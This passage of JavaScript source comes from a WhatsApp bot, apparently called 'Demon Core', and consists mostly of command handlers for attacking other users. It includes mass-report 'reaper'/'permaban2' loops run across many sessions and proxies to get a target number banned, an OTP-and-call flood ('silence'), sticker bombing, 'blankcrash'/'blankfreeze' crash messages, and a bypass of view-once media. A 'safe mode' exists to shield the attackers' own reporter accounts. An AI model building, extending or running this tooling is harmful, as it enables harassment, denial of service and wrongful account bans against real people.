    if (await _dl.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName })) return;
    const _ai = require('./ai_cmds');
    if (await _ai.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName })) return;
  } catch (e) { console.error('[b2] top:', e.message); }
  try {
    const _eu = require('./econ_utils');
    if (await _eu.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName })) return;
  } catch (e) { console.error('[b3] top:', e.message); }
  const _utils = require('./utils');
  if (await _utils.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName, groupAdmins: (typeof groupAdmins !== 'undefined' ? groupAdmins : null) })) return;
} catch (e) { console.error('[utils] top:', e.message); }

try {
  const _extras = require('./extras');
  if (await _extras.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName })) return;
  if (!global.__extrasBoot) {
    global.__extrasBoot = true;
    try { _extras.startScheduler(daddyshy); } catch (e) { console.error('[extras] sched:', e.message); }
    try { _extras.startWebhooks(daddyshy); } catch (e) { console.error('[extras] wh:', e.message); }
  }
} catch (e) { console.error('[extras] top:', e.message); }

// ═══ B1: menu button handler ═══
if (command === 'menu' || command === 'm' || command === 'start') {
  try { await require('./menu_v2').sendMenu(daddyshy, from, msg, 'main'); return; } catch (e) { console.error('[menu_v2]', e.message); }
}

switch (command) {
            // [JID-CMD-V1]
            case "dm-close": {
    const _t = args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant
    if (!_t) return await daddyshy.sendMessage(from, { text: "❌ .dm-close <jid|reply>" }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: `🔨 DM close → ${_t}` }, { quoted: msg })
    if (bughard.safeStatus().enabled && bughard.safeStatus().requireConfirm) { const r = bughard._requestConfirm("dm-close", { target: _t }, String(cleanSender)); return await daddyshy.sendMessage(from, { text: "⚠️ SAFE-MODE: confirm with .yes (" + r.windowSec + "s)" }, { quoted: msg }) }
    return await bughard.safeRun(daddyshy, "dm-close", { target: _t }, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "grp-close": {
    const _gj = from.endsWith("@g.us") ? from : args[0]
    if (!_gj) return await daddyshy.sendMessage(from, { text: "❌ use in group or .grp-close <groupJid>" }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: `🔨 Group close → ${_gj}` }, { quoted: msg })
    if (bughard.safeStatus().enabled && bughard.safeStatus().requireConfirm) { const r = bughard._requestConfirm("grp-close", { target: _gj }, String(cleanSender)); return await daddyshy.sendMessage(from, { text: "⚠️ SAFE-MODE: confirm with .yes (" + r.windowSec + "s)" }, { quoted: msg }) }
    return await bughard.safeRun(daddyshy, "grp-close", { target: _gj }, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "loop-stop": {
    bughard.stop()
    return await daddyshy.sendMessage(from, { text: "🛑 Loop stopped." }, { quoted: msg })
}
case "loop-status": {
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify(bughard.status(), null, 2) + "```" }, { quoted: msg })
}
case "payload-list": {
    const _rows = bughard.payloadList().map(p => `• ${p.id} — ${p.desc} [${p.targets.join(",")}]`)
    return await daddyshy.sendMessage(from, { text: "📦 Payloads:\n" + _rows.join("\n") }, { quoted: msg })
}

            case "reaper-start":
            case "reportban-start": {
    if (!isUserOwner && !isUserSudo) return;
    const _rbNum = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "")
    if (!_rbNum) return await daddyshy.sendMessage(from, { text: "❌ .reaper-start <number|reply>" }, { quoted: msg })
    try {
        const _j = require("./reaper-v2").start(daddyshy, _rbNum, {});
        _j.then(s => daddyshy.sendMessage(from, { text: "💀 REAPER-v2 DONE\ntarget: " + _rbNum + "\nattempts: " + s.attempts + "\nsent: " + s.sent + "\nerrors: " + s.errors + "\nstopReason: " + (s.stopReason || "manual") + "\nelapsed: " + Math.round(s.elapsedMs/1000) + "s" }, { quoted: msg }))
            .catch(e => daddyshy.sendMessage(from, { text: "reaper error: " + e.message }, { quoted: msg }));
        return await daddyshy.sendMessage(from, { text: "💀 REAPER-v2 engaged → " + _rbNum + "\nstop: .reaper-stop\nstatus: .reaper-status" }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
}
case "reaper-stop":
            case "reportban-stop": {
    try { require("./reaper-v2").stop() } catch (e) {}
    try { bughard.stopReport() } catch (e) {}
    return await daddyshy.sendMessage(from, { text: "💀 REAPER stopped." }, { quoted: msg })
}
case "reaper-status":
            case "reportban-status": {
    const _v2 = (() => { try { return require("./reaper-v2").status() } catch { return null } })();
    const _old = (() => { try { return bughard.reportStatus() } catch { return null } })();
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify({ v2: _v2, legacy_report: _old }, null, 2) + "```" }, { quoted: msg })
}

            case "sbomb-start":
case "stickerbomb-start": {
    const _sbT = args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant
    if (!_sbT) return await daddyshy.sendMessage(from, { text: "❌ .sbomb-start <jid|reply> [variant]" }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: `💀 STICKERBOMB → ${_sbT}` }, { quoted: msg })
    if (bughard.safeStatus().enabled && bughard.safeStatus().requireConfirm) { const r = bughard._requestConfirm("sbomb", { target: _sbT }, String(cleanSender)); return await daddyshy.sendMessage(from, { text: "⚠️ SAFE-MODE: confirm with .yes (" + r.windowSec + "s)" }, { quoted: msg }) }
    return await bughard.safeRun(daddyshy, "sbomb", { target: _sbT }, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "sbomb-grp":
case "stickerbomb-grp": {
    const _sbG = from.endsWith("@g.us") ? from : args[0]
    if (!_sbG) return await daddyshy.sendMessage(from, { text: "❌ use in group or .sbomb-grp <groupJid>" }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: `💀 STICKERBOMB group → ${_sbG}` }, { quoted: msg })
    return await bughard.startStickerBombGroup(daddyshy, _sbG, args[1] || "mixed", [100, 300]).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "sbomb-stop":
case "stickerbomb-stop": {
    bughard.sbombStop()
    return await daddyshy.sendMessage(from, { text: "🛑 STICKERBOMB stopped." }, { quoted: msg })
}
case "sbomb-status":
case "stickerbomb-status": {
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify(bughard.sbombStatus(), null, 2) + "```" }, { quoted: msg })
}
case "sbomb-variants": {
    const _v = bughard.sbombVariants().map(v => `• ${v.id} — ${v.desc}`)
    return await daddyshy.sendMessage(from, { text: "🎨 Sticker variants:\n" + _v.join("\n") }, { quoted: msg })
}

            case "permaban2":
case "pban2": {
    const _pb2Tier = (() => { try { return require('./bughub').getUserTier(cleanSender); } catch { return 'free'; } })();
    if (_pb2Tier !== 'god') return await daddyshy.sendMessage(from, { text: "⛧ GOD MODE ONLY — permaban2 is permanent.\nYour tier: " + _pb2Tier.toUpperCase() + "\nUse .mytier to check." }, { quoted: msg });
    const _pb2t = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "")
    if (!_pb2t) return await daddyshy.sendMessage(from, { text: "❌ .permaban2 <number|reply>" }, { quoted: msg })
    const _disc = bughard.permaban2Discover()
    if (!_disc.sessions.length) return await daddyshy.sendMessage(from, { text: "❌ No sessions in ./sessions/. Pair at least one WA account first." }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: `☠️ PERMABAN v2 → ${_pb2t}\nSessions: ${_disc.sessions.length} | Proxies: ${_disc.proxies.length}\nSpread: 8-45s between reports. Runs until banned.` }, { quoted: msg })
    if (bughard.safeStatus().enabled) { if (bughard.safeStatus().requireConfirm) { const r = bughard._requestConfirm("permaban2", { target: _pb2t }, String(cleanSender)); return await daddyshy.sendMessage(from, { text: "⚠️ SAFE-MODE: confirm with .yes (" + r.windowSec + "s)" }, { quoted: msg }) } }
    return await bughard.safeRun(daddyshy, "permaban2", { target: _pb2t }, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "permaban2-stop": {
    bughard.permaban2Stop()
    return await daddyshy.sendMessage(from, { text: "🛑 PERMABAN v2 stopped." }, { quoted: msg })
}
case "permaban2-status": {
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify(bughard.permaban2Status(), null, 2) + "```" }, { quoted: msg })
}
case "permaban2-discover": {
    const _d2 = bughard.permaban2Discover()
    const _out = "Sessions: " + _d2.sessions.length + "\n" + _d2.sessions.map(s => `• ${s.id} (${s.me || "?"}) proxy=${s.proxy ? (s.proxy.host || s.proxy) : "none"}`).join("\n") + "\n\nProxies: " + _d2.proxies.length
    return await daddyshy.sendMessage(from, { text: "🔍 " + _out }, { quoted: msg })
}

            case "safe-on": {
    const c = bughard.safeEnable()
    return await daddyshy.sendMessage(from, { text: "🛡️ SAFE MODE ON\nage-gate: " + c.minAccountAgeHours + "h | cap: " + c.dailyCapPerSession + "/session/day | spike-stop: " + c.errorSpikePercent + "%" }, { quoted: msg })
}
case "safe-off": {
    bughard.safeDisable()
    return await daddyshy.sendMessage(from, { text: "⚠️ SAFE MODE OFF — aggressive commands run raw. Reporter accounts may get banned." }, { quoted: msg })
}
case "safe-config": {
    const c = bughard.safeStatus()
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify(c, null, 2) + "```" }, { quoted: msg })
}
case "safe-preflight": {
    const pf = bughard.safePreflight()
    const usable = pf.sessions.map(s => `✅ ${s.id} age=${s.age.toFixed(1)}h used=${s.sent}/${s.cap}`).join("\n") || "(none)"
    const warn = pf.warnings.length ? "\n\n⚠️ skipped:\n" + pf.warnings.join("\n") : ""
    return await daddyshy.sendMessage(from, { text: "🛡️ Preflight:\n" + usable + warn + "\n\nOK: " + pf.ok }, { quoted: msg })
}
case "safe-yes":
case "yes": {
    const p = bughard.confirmResolve(String(cleanSender))
    if (!p) return await daddyshy.sendMessage(from, { text: "❌ No pending confirm (or expired)." }, { quoted: msg })
    await daddyshy.sendMessage(from, { text: "✅ Confirmed. Firing " + p.action + "..." }, { quoted: msg })
    const target = p.args.target
    try {
      if (p.action === "permaban2") await bughard.safeRun(daddyshy, "permaban2", { target }, {})
      else if (p.action === "reaper") await bughard.safeRun(daddyshy, "reaper", { target }, {})
      else if (p.action === "dm-close") await bughard.safeRun(daddyshy, "dm-close", { target }, {})
      else if (p.action === "sbomb") await bughard.safeRun(daddyshy, "sbomb", { target }, {})
      else if (p.action === "permaban") await bughard.safeRun(daddyshy, "permaban", { target }, {})
      else if (p.action === "silence") await bughard.silenceRun(daddyshy, target, {})
    } catch (e) { await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }) }
    return
}
case "safe-no": {
    bughard.confirmCancel(String(cleanSender))
    return await daddyshy.sendMessage(from, { text: "🚫 Cancelled." }, { quoted: msg })
}
case "reaper-start2":
case "permaban2-safe": {
    const _p2sTier = (() => { try { return require('./bughub').getUserTier(cleanSender); } catch { return 'free'; } })();
    if (_p2sTier !== 'god') return await daddyshy.sendMessage(from, { text: "⛧ GOD MODE ONLY" }, { quoted: msg });
    const _t2s = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "")
    if (!_t2s) return await daddyshy.sendMessage(from, { text: "❌ .permaban2-safe <number|reply>" }, { quoted: msg })
    const cfgS = bughard.safeStatus()
    if (cfgS.enabled && cfgS.requireConfirm) {
      const r = bughard._requestConfirm("permaban2", { target: _t2s }, String(cleanSender))
      return await daddyshy.sendMessage(from, { text: "⚠️ SAFE-MODE confirm: report loop on " + _t2s + " from usable sessions. Reply .yes within " + r.windowSec + "s or .no to cancel." }, { quoted: msg })
    }
    return await bughard.safeRun(daddyshy, "permaban2", { target: _t2s }, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}

            case "silence":
case "otp-lock": {
    const _slT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "")
    if (!_slT) return await daddyshy.sendMessage(from, { text: "❌ .silence <number|reply>" }, { quoted: msg })
    const _slCfg = bughard.safeStatus()
    if (_slCfg.enabled && _slCfg.requireConfirm) {
        const r = bughard._requestConfirm("silence", { target: _slT }, String(cleanSender))
        return await daddyshy.sendMessage(from, { text: "🛡️ SILENCE confirm → " + _slT + "\nOTP+call flood to trigger WA throttle. Reply .yes within " + r.windowSec + "s" }, { quoted: msg })
    }
    return await bughard.silenceRun(daddyshy, _slT, {}).catch(e => daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }))
}
case "silence-stop":
case "otp-unlock": {
    bughard.silenceStop()
    return await daddyshy.sendMessage(from, { text: "🔓 SILENCE stopped." }, { quoted: msg })
}
case "silence-status": {
    return await daddyshy.sendMessage(from, { text: "```" + JSON.stringify(bughard.silenceStatus(), null, 2) + "```" }, { quoted: msg })
}

            case "jid": {
              const _myJid = sender;
              const _chatJid = from;
              const _isGrp = String(_chatJid).endsWith('@g.us');
              const _info = _isGrp
                ? "📱 *Your JID:*\n" + _myJid + "\n\n👥 *Group JID:*\n" + _chatJid
                : "📱 *Your JID:*\n" + _myJid + "\n\n💬 *Chat JID:*\n" + _chatJid;
              if (_isGrp) {
                try {
                  await daddyshy.sendMessage(_myJid, { text: _info });
                  await daddyshy.sendMessage(from, { text: "✅ JID sent to your DM" }, { quoted: msg });
                } catch (e) {
                  await daddyshy.sendMessage(from, { text: "❌ Couldn't DM you (privacy). Here it is:\n\n" + _info }, { quoted: msg });
                }
              } else {
                await daddyshy.sendMessage(from, { text: _info }, { quoted: msg });
              }
              break;
            }

            case "vv":
case "vv2": {
    const mode = command === "vv2" ? "dm" : "chat";
    const ctx = msg.message?.extendedTextMessage?.contextInfo;
    const qid = ctx?.stanzaId;
    if (!qid) {
        return await daddyshy.sendMessage(from, { text: "Reply to a view-once message with ." + command }, { quoted: msg });
    }

    let media = global.__vvCache?.get(qid);
    let source = "cache";

    if (!media && ctx?.quotedMessage) {
        const wrap = ctx.quotedMessage.viewOnceMessage?.message
                  || ctx.quotedMessage.viewOnceMessageV2?.message
                  || ctx.quotedMessage.viewOnceMessageV2Extension?.message
                  || ctx.quotedMessage;
        const target = wrap.imageMessage || wrap.videoMessage || wrap.audioMessage;
        if (target) {
            try {
                const buf = await downloadMediaMessage(
                    { message: wrap, key: { id: qid, remoteJid: from, fromMe: false } },
                    "buffer", {}, { logger: __vvLogger }
                );
                media = {
                    buf,
                    type: wrap.imageMessage ? "image" : wrap.videoMessage ? "video" : "audio",
                    caption: target.caption || ""
                };
                source = "live";
                if (global.__vvCache) global.__vvCache.set(qid, media);
            } catch (e) {}
        }
    }

    if (!media) {
        return await daddyshy.sendMessage(from, {
            text: "View-once not retrievable. Cache miss + no live copy. Bot must be online when it arrives. ID: " + qid
        }, { quoted: msg });
    }

    const dest = mode === "dm" ? sender : from;
    try {
        if (media.type === "image") {
            await daddyshy.sendMessage(dest, { image: media.buf, caption: media.caption || "View-once retrieved" });
        } else if (media.type === "audio") {
            await daddyshy.sendMessage(dest, { audio: media.buf, mimetype: "audio/mp4", ptt: true });
        } else {
            await daddyshy.sendMessage(dest, { video: media.buf, caption: media.caption || "View-once retrieved" });
        }
        if (mode === "dm") {
            await daddyshy.sendMessage(from, { text: "Sent to your DM" }, { quoted: msg });
        }
    } catch (e) {
        await daddyshy.sendMessage(from, { text: "ERR " + e.message }, { quoted: msg });
    }
    break;
}

            case "addcmd": {
              const _raw = args.join(" ");
              const _sp = _raw.indexOf(" ");
              if (_sp === -1) return await daddyshy.sendMessage(from, { text: "❌ Usage: .addcmd <name> <reply>" }, { quoted: msg });
              const _name = _raw.slice(0, _sp).toLowerCase().replace(/[^a-z0-9_-]/g, "");
              const _replyText = _raw.slice(_sp + 1).trim();
              if (!_name || !_replyText) return await daddyshy.sendMessage(from, { text: "❌ Bad name or empty reply" }, { quoted: msg });
              try {
                const _p = require('path').join(__dirname, 'simple-commands.json');
                const _db = require('fs').existsSync(_p) ? JSON.parse(require('fs').readFileSync(_p, 'utf8')) : {};
                const _existed = !!_db[_name];
                _db[_name] = _replyText;
                require('fs').writeFileSync(_p, JSON.stringify(_db, null, 2));
                return await daddyshy.sendMessage(from, { text: `✅ ${_existed ? 'Updated' : 'Added'}: .${_name}` }, { quoted: msg });
              } catch (e) { return await daddyshy.sendMessage(from, { text: `❌ ${e.message}` }, { quoted: msg }); }
            }


            // ========================================================
            // MENU 1 — GENERAL MENU
            // ========================================================
            case "zay":
case "menu": {
    // Ensure IMG is accessible. If 'IMG' is a global variable, this works. 
    // If it's local, make sure it's defined before this case.
    const menuImage = typeof IMG !== 'undefined' ? IMG : null;

    if (!menuImage) {
        console.warn("IMG variable is undefined!");
        await daddyshy.sendMessage(from, { text: "Error: Image config missing." }, { quoted: msg });
        return;
    }

    const teks = `
╔═⛧  𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄  ⛧═╗
⛧ ᴏᴡɴᴇʀ : ᴅᴇᴍᴏɴ ᴄᴏʀᴇ
⛥ ᴜꜱᴇʀ : ${pushName}
⛧ ᴘʀᴇꜰɪχ : [ ${prefix} ]
⛥ ᴠᴇʀꜱɪᴏɴ : ᴠ1.0.0
╚═⛧ 666 ⛧═╝

╚⛧ \`ɢᴇɴᴇʀᴀʟ ᴍᴇɴᴜ\`
⛧ .ᴘɪɴɢ
⛧ .ᴅᴇᴠɪᴄᴇ
⛧ .ɢᴇᴛ ɪᴅ
⛧ .ᴄʜᴇᴄᴋ <ɴᴜᴍʙᴇʀ>
⛧ .ꜱᴜᴅᴏ <ɴᴜᴍʙᴇʀ>
⛧ .ᴅᴇʟꜱᴜᴅᴏ <ɴᴜᴍʙᴇʀ>
⛧ .ꜱᴇʟꜰ / .ᴘᴜʙʟɪᴄ

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ cold fx ᴛᴇᴄʜ
`;


if (!global.__bugMenuMedia) {
                    global.__bugMenuMedia = await prepareWAMessageMedia(
    { image: { url: menuImage } },
    { upload: daddyshy.waUploadToServer }
);
                }
                const preparedMenuMedia = global.__bugMenuMedia;

/* __menuVideoPrepended */
                try {
                    const _mvp = require("path").join(__dirname, "menu.mp4");
                    if (require("fs").existsSync(_mvp)) {
                        const _mvb = require("fs").readFileSync(_mvp);
                        await daddyshy.sendMessage(from, {
                            video: _mvb,
                            caption: teks,
                            mimetype: "video/mp4",
                            gifPlayback: false
                        }, { quoted: msg });
                    }
                } catch (_mve) {
                    console.log("[MENU] video prepend err:", _mve.message);
                }
const interactiveMessage = proto.Message.InteractiveMessage.create({
    header: proto.Message.InteractiveMessage.Header.create({
        title: teks,
        hasMediaAttachment: true,
        imageMessage: preparedMenuMedia.imageMessage
    }),
    body: proto.Message.InteractiveMessage.Body.create({
        text: "📋 General Menu"
    }),
    footer: proto.Message.InteractiveMessage.Footer.create({
        text: "Powered by 𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄"
    }),
    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
        messageParamsJson: JSON.stringify({
            name: "main_menu",
            paramsJson: {
                screen: "main_menu",
                buttons: [
                    {
                        name: "quick_reply",
                        buttonParamsJson: JSON.stringify({
                            title: "Main Menu",
                            sections: [{
                                title: "Options",
                                highlight_label: "",
                                rows: [{
                                    header: "Home",
                                    title: "Home",
                                    description: "Go back home",
                                    id: ".mainmenu"
                                }, {
                            header: "Check",
                            title: "Number Health",
                            description: "Check number health score",
                            id: ".check"
                        }]
                            }]
                        })
                    },
                    {
                        name: "quick_reply",
                        buttonParamsJson: JSON.stringify({
                            title: "Bugs",
                            sections: [{
                                title: "Bug Me",
                                highlight_label: "",
                                rows: [{
                                    header: "Bug 1",
                                    title: "Bug 1",
                                    description: "Send bug",
                                    id: ".bugmenu"
                                }]
                            }]
                        })
                    }
                ]
            }
        })
    })
});

const menuMessage = generateWAMessageFromContent(
    from,
    {
        viewOnceMessage: {
            message: {
                messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2
                },
                interactiveMessage
            }
        }
    },
    {
        userJid: daddyshy.user.id,
        quoted: msg
    }
);

await daddyshy.relayMessage(
    from,
    menuMessage.message,
    { messageId: menuMessage.key.id }
);

    break;
}

            // ========================================================
            // MENU 2 — MAIN MENU (group manager)
            // ========================================================
            case "mainmenu": {
                console.log("[DEBUG] ENTERED MAINMENU");
                const teks = `
╔═⛧  𝐃  𝐄  𝐌  𝐎  𝐍  ⛧  𝐂  𝐎  𝐑  𝐄  ⛧═╗
⛧ ᴏᴡɴᴇʀ : ᴅᴇᴍᴏɴ ᴄᴏʀᴇ
⛥ ᴜꜱᴇʀ : ${pushName}
⛧ ᴘʀᴇꜰɪχ : [ ${prefix} ]
⛥ ᴠᴇʀꜱɪᴏɴ : ᴠ1.0.0
╚═⛧ 666 ⛧═╝

╚⛧ \`ɢʀᴏᴜᴘ ᴍᴀɴᴀɢᴇʀ\`
⛧ .antilink on/off
⛧ .antistatus on/off
⛧ .antispam on/off
⛧ .antifwd on/off
⛧ .antibadword on/off
⛧ .welcome on/off
⛧ .goodbye on/off
⛧ .warn @user
⛧ .kick @user
⛧ .tagall <msg>

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴅᴇᴍᴏɴ ᴄᴏʀᴇ ᴛᴇᴄʜ
`
                
                console.log("[MAINMENU] Starting image preparation");
                const preparedMenuMedia = await prepareWAMessageMedia(
                    { image: { url: IMG } },
                    { upload: daddyshy.waUploadToServer }
                );
                console.log("[MAINMENU] Image preparation complete");

                const interactiveMessage = proto.Message.InteractiveMessage.create({
                    header: proto.Message.InteractiveMessage.Header.create({
                        title: teks,
                        hasMediaAttachment: true,
                        imageMessage: preparedMenuMedia.imageMessage
                    }),
                    body: proto.Message.InteractiveMessage.Body.create({
                        text: teks
                    }),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                        messageParamsJson: JSON.stringify({
                            name: "main_menu",
                            paramsJson: {
                                screen: "main_menu",
                                buttons: [
                                    {
                                        name: "quick_reply",
                                        buttonParamsJson: JSON.stringify({
                                            title: "ᴍᴇɴᴜ",
                                            sections: [{
                                                title: "Options",
                                                rows: [{
                                                    header: "Menu",
                                                    title: "Open Menu",
                                                    description: "Return to the general menu",
                                                    id: ".menu"
                                                }]
                                            }]
                                        })
                                    },
                                    {
                                        name: "quick_reply",
                                        buttonParamsJson: JSON.stringify({
                                            title: "ʙᴜɢs",
                                            sections: [{
                                                title: "Options",
                                                rows: [{
                                                    header: "Bugs",
                                                    title: "Open Bug Menu",
                                                    description: "View the bug menu",
                                                    id: ".bugmenu"
                                                }]
                                            }]
                                        })
                                    }
                                ]
                            }
                        })
                    })
                });

                console.log("[MAINMENU] WAMessage generated");
                const menuMessage = generateWAMessageFromContent(
                    from,
                    {
                        viewOnceMessage: {
                            message: {
                                messageContextInfo: {
                                    deviceListMetadata: {},
                                    deviceListMetadataVersion: 2
                                },
                                interactiveMessage
                            }
                        }
                    },
                    {
                        userJid: daddyshy.user.id,
                        quoted: msg
                    }
                );

                console.log("[MAINMENU] Starting relay");
                await daddyshy.relayMessage(
                    from,
                    menuMessage.message,
                    { messageId: menuMessage.key.id }
                );
                console.log("[MAINMENU] Relay complete");

            }
            break

            // ========================================================
            // MENU 3 — BUG MENU
            // ========================================================
            // ========================================================
            // MENU 3 — BUG MENU (upgraded v3: tabs, admin gate, stats)
            // ========================================================
            case "blankcrash": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'blank-crash'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'blank-crash',args,msg); } } catch(_e){}
                const _bcT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_bcT) return await daddyshy.sendMessage(from, { text: "❌ .blankcrash <number> [count 1-1000]" }, { quoted: msg });
                const _bcN = parseInt(args[1]) || 100;
                const _bcR = bugblank.start("blankcrash", daddyshy, _bcT + "@s.whatsapp.net", _bcN);
                return await daddyshy.sendMessage(from, { text: "⚡ BLANKCRASH -> " + _bcT + "\nDuration: ~" + Math.round(_bcR.durationMs/60000) + "min\nJob: " + _bcR.id }, { quoted: msg });
            }
            case "blankfreeze": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'blank-freeze'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'blank-freeze',args,msg); } } catch(_e){}
                const _bfT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_bfT) return await daddyshy.sendMessage(from, { text: "❌ .blankfreeze <number> [count 1-1000]" }, { quoted: msg });
                const _bfN = parseInt(args[1]) || 500;
                const _bfR = bugblank.start("blankfreeze", daddyshy, _bfT + "@s.whatsapp.net", _bfN);
                return await daddyshy.sendMessage(from, { text: "🧊 BLANKFREEZE -> " + _bfT + "\nDuration: ~" + Math.round(_bfR.durationMs/60000) + "min\nJob: " + _bfR.id }, { quoted: msg });
            }
            case "blankperma": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'blank-perma'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'blank-perma',args,msg); } } catch(_e){}
                const _bpT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_bpT) return await daddyshy.sendMessage(from, { text: "❌ .blankperma <number>" }, { quoted: msg });
                const _bpR = bugblank.start("blankperma", daddyshy, _bpT + "@s.whatsapp.net", 1000);
                return await daddyshy.sendMessage(from, { text: "💀 BLANKPERMA -> " + _bpT + "\nRuns until reboot. Stop: .blankstop " + _bpR.id }, { quoted: msg });
            }
            case "blankstop": {
                const _bsId = args[0];
                const _bsN = _bsId ? (bugblank.stop(_bsId) ? 1 : 0) : bugblank.stopAll();
                return await daddyshy.sendMessage(from, { text: "🛑 Stopped " + _bsN + " job(s)." }, { quoted: msg });
            }
            case "blanklist": {
                const _bl = bugblank.list();
                const _blTxt = _bl.length
                    ? _bl.map(j => "• " + j.id + "\n  " + j.type + " -> " + j.target.replace("@s.whatsapp.net","") + "\n  sent: " + j.sent).join("\n")
                    : "No active blank jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _blTxt + "```" }, { quoted: msg });
            }
            case "perm-blankclick": {
                const _pcT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
                if (!_pcT) return await daddyshy.sendMessage(from, { text: "❌ .perm-blankclick <number>" }, { quoted: msg });
                const _pcR = bugblank.start("blankclick", daddyshy, _pcT + "@s.whatsapp.net", 1000);
                return await daddyshy.sendMessage(from, { text: "💀 PERM-BLANKCLICK -> " + _pcT + "\nRuns until reboot. Stop: .blankstop " + _pcR.id }, { quoted: msg });
            }
            case "perm-blankclick-status": {
                const _pcs = bugblank.list().filter(j => j.type === "blankclick");
                const _pcsTxt = _pcs.length
                    ? _pcs.map(j => "• " + j.id + " -> " + j.target.replace("@s.whatsapp.net","") + "\n  sent: " + j.sent).join("\n")
                    : "No active perm-blankclick jobs.";
                return await daddyshy.sendMessage(from, { text: "```" + _pcsTxt + "```" }, { quoted: msg });
            }
            case "ban-cooldown-status": {
                const _bgs = require("./ban-guard").listCooldowns();
                const _bgsTxt = _bgs.length ? _bgs.map(x => "• " + x.target.replace("@s.whatsapp.net","") + " — " + Math.ceil(x.remainingMs/60000) + "min").join("\n") : "No active cooldowns.";
                return await daddyshy.sendMessage(from, { text: "```" + _bgsTxt + "```" }, { quoted: msg });
            }
            case "ban-cooldown-clear": {
                const _bgcT = (args[0] || "").replace(/\D/g, "");
                if (!_bgcT) return await daddyshy.sendMessage(from, { text: "❌ .ban-cooldown-clear <number>" }, { quoted: msg });
                require("./ban-guard").clearCooldown(_bgcT + "@s.whatsapp.net");
                return await daddyshy.sendMessage(from, { text: "✅ cleared " + _bgcT }, { quoted: msg });
            }
            case "lock-target": {
